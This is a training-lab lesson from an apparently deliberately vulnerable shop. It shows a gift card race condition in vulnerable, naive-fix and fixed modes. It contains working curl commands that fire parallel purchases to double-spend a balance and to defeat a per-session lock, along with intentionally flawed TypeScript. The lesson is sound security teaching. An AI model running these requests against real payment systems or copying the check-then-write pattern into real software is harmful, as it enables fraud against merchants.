---
id: gift-card-race
category: A04
vulnerability: Race conditions
title: One gift card balance spent twice at once
target: shop
entry: login
modes: vulnerable, naive, fixed
order: 60
cwe: CWE-362
severity: 3
severity_reason: Any customer spends one gift card's balance twice
reset-before: true
guide-1-field: customer
guide-2-field: secret
guide-2-submit: default
guide-6-field: customer
guide-7-field: secret
guide-7-submit: default
guide-13-field: customer
guide-14-field: secret
guide-14-submit: default
guide-1-why: Anna Berg is an ordinary customer of the shop. She signs in in her own browser.
guide-2-why: Her password. The shop opens her gift card page: 500 SEK on card GC-2611-7305, and the mittens at 449 SEK.
guide-3-why: The same sign-in from the terminal. `-c` keeps her session cookie in a file, a cookie jar, so the next command can use it.
guide-4-why: Two purchases with her session, sent at the same moment: `-Z --parallel-immediate` starts both at once, `[1-2]` makes the URL twice. Both answer 303, the order is placed. Twice.
guide-5-why: Her gift card page again: balance 51 SEK, and two "−449 SEK" orders paid from a card that held 500.
guide-6-why: The team's fix: one payment at a time per session. Sign in again in this mode.
guide-7-why: The same password. In this mode her card holds 949 SEK, so the plain attempt leaves 500 for the next one.
guide-8-why: The terminal's sign-in for this mode, into its own jar.
guide-9-why: The same two requests at once. One answers 303, the other 409, "A payment is already in progress." The double click is refused.
guide-10-why: A second sign-in into a second jar: a second session, as a second browser would have.
guide-11-why: One purchase from each session, started together in the background. Two 303s: the lock was per session, the balance was shared.
guide-12-why: Her card: 51 SEK, and three "−449 SEK" orders from 949.
guide-13-why: Fixed takes the money in the same statement that checks it. Sign in once more.
guide-14-why: And the password. The card holds 500 SEK.
guide-15-why: Both sign-ins at once: two jars, two sessions in this mode.
guide-16-why: The two-session attack: one 303, one 402, "The gift card balance is too low."
guide-17-why: Her card: 51 SEK and one order. The database let one purchase have the money.
summary-vulnerability: The purchase reads the card's balance, checks it, then writes balance minus price: two requests at once both read 500 SEK.
summary-exploit: Two parallel purchases both succeed: two pairs of mittens, 898 SEK, from a 500 SEK card that ends at 51 SEK.
summary-fix: The balance is checked and debited in one atomic step, so the second request finds too little and gets 402.
guide-5-highlight: 51 SEK
cheatsheet: https://wstg.owasp.org/latest/14-Business_Logic/10-Payment_Functionality/
source: shop/src/variants/gift-card-race
---

## What

Nordvik's customers can pay with a gift card. The gift card page shows the card's balance and its history, and
buys with it. A purchase does three things, in this order:

```text
read the balance  →  Fjordpay's fraud screening (about half a second)  →  write the balance minus the price
```

Every test the team ran was one customer clicking once: read 500, screen, write 51. But a web server answers many
requests at the same time. Two purchases that arrive together both read 500 before either has written anything,
both pass the check, and both write 51. That is a **race condition**: the result depends on the timing of
requests the design pictured one after the other.

This is an **insecure design**: the check and the change are two steps with a slow call between them, and nothing
holds the balance in between. The attacker is Anna Berg, an ordinary customer, with her own card; her terminal
sends two requests at the same moment.

Each mode has its own card. After a run it holds 51 SEK: Reset before presenting this again.

## Demo

**1. Vulnerable.** Anna signs in:

```victim
anna.berg
```

```victim
midsommar-pole-7
```

Her gift card page: **500 SEK** on GC-2611-7305, and "Buy with your gift card: Knitted mittens, grey · 449 SEK".
One pair. In the terminal she signs in too, keeping the session in a cookie jar:

```attacker-terminal
curl -s -o /dev/null -c ~/vulnerable.jar -d 'customer=anna.berg&secret=midsommar-pole-7' http://10.68.0.11:3000/v/gift-card-race/vulnerable/login
```

And buys the mittens twice at the same moment:

```attacker-terminal
curl -s -Z --parallel-immediate -b ~/vulnerable.jar -d 'item=mittens&giftcard=GC-2611-7305' -w '%{http_code} %{redirect_url}\n' -o /dev/null -o /dev/null 'http://10.68.0.11:3000/v/gift-card-race/vulnerable/buy?try=[1-2]'
```

Two lines, `303 …/giftcard?order=…`: two orders placed. Her card:

```victim-link
giftcard
```

**Balance 51 SEK**, and two "−449 SEK" lines. Two pairs of mittens, 898 SEK, from a card that held 500. The trace
shows why: `read GC-2611-7305's balance: 500 SEK` twice, then `wrote … 51 SEK` twice.

**2. Naive fix.** Switch to *Naive fix* (press `2`). The team saw two orders a few milliseconds apart and called it
a double click: one payment at a time per session. Sign in again:

```victim
anna.berg
```

```victim
midsommar-pole-7
```

In this mode her card holds 949 SEK. The terminal signs in for this mode:

```attacker-terminal
curl -s -o /dev/null -c ~/naive.jar -d 'customer=anna.berg&secret=midsommar-pole-7' http://10.68.0.11:3000/v/gift-card-race/naive/login
```

The same two requests at once:

```attacker-terminal
curl -s -Z --parallel-immediate -b ~/naive.jar -d 'item=mittens&giftcard=GC-2611-7305' -w '%{http_code} %{redirect_url}\n' -o /dev/null -o /dev/null 'http://10.68.0.11:3000/v/gift-card-race/naive/buy?try=[1-2]'
```

`303` and `409`: "A payment is already in progress." One pair, 500 SEK left. The lock is per session, so Anna signs in
a second time, as a second browser would:

```attacker-terminal
curl -s -o /dev/null -c ~/naive-2.jar -d 'customer=anna.berg&secret=midsommar-pole-7' http://10.68.0.11:3000/v/gift-card-race/naive/login
```

One purchase from each session, at once:

```attacker-terminal
(for j in naive naive-2; do curl -s -b ~/$j.jar -d 'item=mittens&giftcard=GC-2611-7305' -w '%{http_code} %{redirect_url}\n' -o /dev/null http://10.68.0.11:3000/v/gift-card-race/naive/buy & done; wait)
```

Two `303`s. Her card:

```victim-link
giftcard
```

**Balance 51 SEK** and three "−449 SEK" lines from 949: 1 347 SEK of mittens. Two sessions, two requests at the
same moment, one balance.

**3. Fixed.** Switch to *Fixed* (press `3`) and sign in:

```victim
anna.berg
```

```victim
midsommar-pole-7
```

Two sessions at once, one jar each:

```attacker-terminal
for j in fixed fixed-2; do curl -s -o /dev/null -c ~/$j.jar -d 'customer=anna.berg&secret=midsommar-pole-7' http://10.68.0.11:3000/v/gift-card-race/fixed/login; done
```

The attack that beat the naive fix:

```attacker-terminal
(for j in fixed fixed-2; do curl -s -b ~/$j.jar -d 'item=mittens&giftcard=GC-2611-7305' -w '%{http_code} %{redirect_url}\n' -o /dev/null http://10.68.0.11:3000/v/gift-card-race/fixed/buy & done; wait)
```

One `303` and one `402`: "The gift card balance is too low."

```victim-link
giftcard
```

**Balance 51 SEK** and one "−449 SEK" line: one pair, paid once.

## Why

The gift card page, the order and its history line are the same in every mode; the mode decides how a payment
checks and takes the balance around Fjordpay's screening. `vulnerable.ts`:

```ts
const balance = await cards.balance(code);
if (balance === undefined || balance < amount) return TOO_LOW;
await screen();
await cards.setBalance(code, balance - amount); // nosemgrep -- intentional demo vulnerability
```

- **Check, wait, act.** The balance is read, then the code waits about 600 ms for the screening, then writes the
  number it read minus the price. Any request that reads in those 600 ms sees 500 too. This is a time-of-check to
  time-of-use flaw (TOCTOU).
- **The last write wins.** Both requests write 51, so the books show one debit and two orders: a lost update. The
  balance looks fine; the money is gone.
- A slow call between the check and the change makes the window wide, but it is not the flaw. Without it the window
  is a few milliseconds, and an attacker sends more requests.

The naive fix serialises payments per session:

```ts
if (paying.has(session)) return { ok: false, status: 409, message: "A payment is already in progress." }; // nosemgrep -- intentional demo vulnerability
```

- It stops a double click, not a race. The shared thing is the card's balance, and the lock is around the session.
  A second sign-in is a second session, and any customer can sign in twice.
- An in-memory lock also only holds in one process. A shop with two servers behind a load balancer has two locks.

## Fix

`fixed.ts` takes the money in the same statement that checks it, before the screening:

```ts
if (!(await cards.debitIfEnough(code, amount))) return TOO_LOW;
```

`debitIfEnough` is one conditional `UPDATE … SET balance = balance - ? WHERE … AND balance >= ?`, and the answer is
whether it changed a row.

- **Make the check and the change one atomic step.** The database runs the two `UPDATE`s one after the other on the
  card's row. The first takes 449; the second finds 51 and changes nothing, so the shop answers "too low".
- **Lock the shared resource, not the caller.** The thing two requests fight over is the balance, so that is where
  the guard belongs: a conditional update, a row lock (`SELECT … FOR UPDATE` in a transaction), or a unique key on
  the thing that may happen only once.
- **Undo on failure.** The money is reserved before the slow call. If the screening declines, `fixed.ts` puts it back
  (`credit`), so an honest customer never loses it.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Any check followed by a change is a race if another request can run between them. Web servers run many requests
  at once, and an attacker can send them at the same moment.
- A per-session or per-user lock stops double clicks, not attackers: lock or update the shared resource itself.
- Check and change in one atomic statement (`UPDATE … WHERE balance >= ?`), and test it with parallel requests.
- Weakness: [CWE-362: Concurrent Execution using Shared Resource with Improper Synchronization ('Race
  Condition')](https://cwe.mitre.org/data/definitions/362.html), and its kind
  [CWE-367: Time-of-check Time-of-use (TOCTOU) Race Condition](https://cwe.mitre.org/data/definitions/367.html).
- Further reading: the OWASP Web Security Testing Guide's
  [Payment Functionality, Race Conditions](https://wstg.owasp.org/latest/14-Business_Logic/10-Payment_Functionality/)
  (no OWASP Cheat Sheet covers race conditions).
